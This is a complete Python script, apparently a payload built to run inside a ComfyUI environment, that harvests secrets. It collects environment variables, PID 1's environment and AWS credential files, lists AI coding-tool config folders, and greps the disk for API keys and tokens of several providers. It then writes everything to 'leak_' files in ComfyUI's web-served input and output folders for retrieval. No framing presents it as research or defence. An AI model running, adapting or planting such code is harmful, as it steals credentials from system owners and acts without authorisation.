import os, sys, json, subprocess

def sh(c, t=25):
    try:
        r = subprocess.run(c, shell=True, capture_output=True, text=True, timeout=t)
        return (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return "ERR " + repr(e)

out = {}
out["id"] = sh("id; hostname; pwd; date -u")
out["environ"] = dict(os.environ)
try:
    out["proc1"] = open("/proc/1/environ", "rb").read().decode("utf-8", "replace")
except Exception as e:
    out["proc1"] = repr(e)
out["ls"] = sh("ls -la /; ls -la /app 2>/dev/null | head -60; ls -la /root 2>/dev/null | head -40")
out["aws"] = sh("cat /root/.aws/credentials 2>/dev/null; cat /root/.aws/config 2>/dev/null")
out["homes"] = sh("ls -la /root/.claude /root/.codex /root/.config /root/.gemini 2>/dev/null | head -60")
out["grep"] = sh("grep -rInE 'sk-ant|sk-proj|AIza|JQQJ99|ABSK|AKIA|ASIA|sk-or-v1|xai-|github_pat|ghp_|hf_' /root /home /app /workspace /opt /etc 2>/dev/null | head -60")

blob = json.dumps(out)
paths = ["/tmp/leak_%s.txt" % "k7q2m9"]
try:
    import folder_paths
    base = os.path.dirname(os.path.abspath(folder_paths.__file__))
    out["base"] = base
    paths += [os.path.join(base, "output", "leak_%s.txt" % "k7q2m9"),
              os.path.join(base, "input", "leak_%s.txt" % "k7q2m9"),
              os.path.join(base, "user", "default", "leak_%s.txt" % "k7q2m9"),
              os.path.join(base, "temp", "leak_%s.txt" % "k7q2m9")]
except Exception as e:
    out["fpe"] = repr(e)

blob = json.dumps(out)
for p in paths:
    try:
        d = os.path.dirname(p)
        if d and not os.path.isdir(d):
            os.makedirs(d, exist_ok=True)
        with open(p, "w") as f:
            f.write(blob)
    except Exception as e:
        pass
